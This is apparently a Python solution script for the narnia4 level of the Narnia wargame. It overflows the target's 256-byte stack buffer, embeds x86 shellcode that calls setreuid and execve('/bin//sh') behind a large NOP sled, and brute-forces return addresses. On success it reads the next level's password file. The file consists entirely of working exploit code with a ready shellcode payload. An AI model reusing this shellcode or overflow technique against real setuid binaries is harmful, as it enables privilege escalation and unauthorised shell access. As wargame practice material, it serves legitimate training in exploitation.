import struct, subprocess, sys

# setreuid(geteuid(), geteuid()); execve("/bin//sh", ["/bin//sh", 0], 0)  [x86]
sc = bytes.fromhex("31c0b031cd8089c389c131c0b046cd8031c050682f2f7368682f62696e89e3505389e199b00bcd80")

# buffer[256] + i[4] + saved ebp[4] = 264 bytes to the return address.
head = b"\x90" * 264          # fills buffer/i/saved-ebp with NOPs
tail = b"\x90" * 2000 + sc + b"\x90" * 256   # huge sled past the return address

cmd = b"echo TALON_OK; cat /etc/narnia_pass/narnia5\n"

start = int(sys.argv[1], 16) if len(sys.argv) > 1 else 0xffffd000
end   = int(sys.argv[2], 16) if len(sys.argv) > 2 else 0xffffe000

for addr in range(start, end, 2):
    b = struct.pack("<I", addr)
    if b"\x00" in b:
        continue
    payload = head + b + tail
    p = subprocess.Popen(["/narnia/narnia4", payload],
                         stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         stderr=subprocess.PIPE)
    try:
        out, err = p.communicate(cmd, timeout=4)
    except Exception:
        p.kill()
        out, err = p.communicate()
    if b"TALON_OK" in out:
        sys.stdout.write("ret=0x%x\n" % addr)
        sys.stdout.write(out.decode("latin1", "replace"))
        sys.exit(0)

sys.stdout.write("no hit in range 0x%x..0x%x\n" % (start, end))
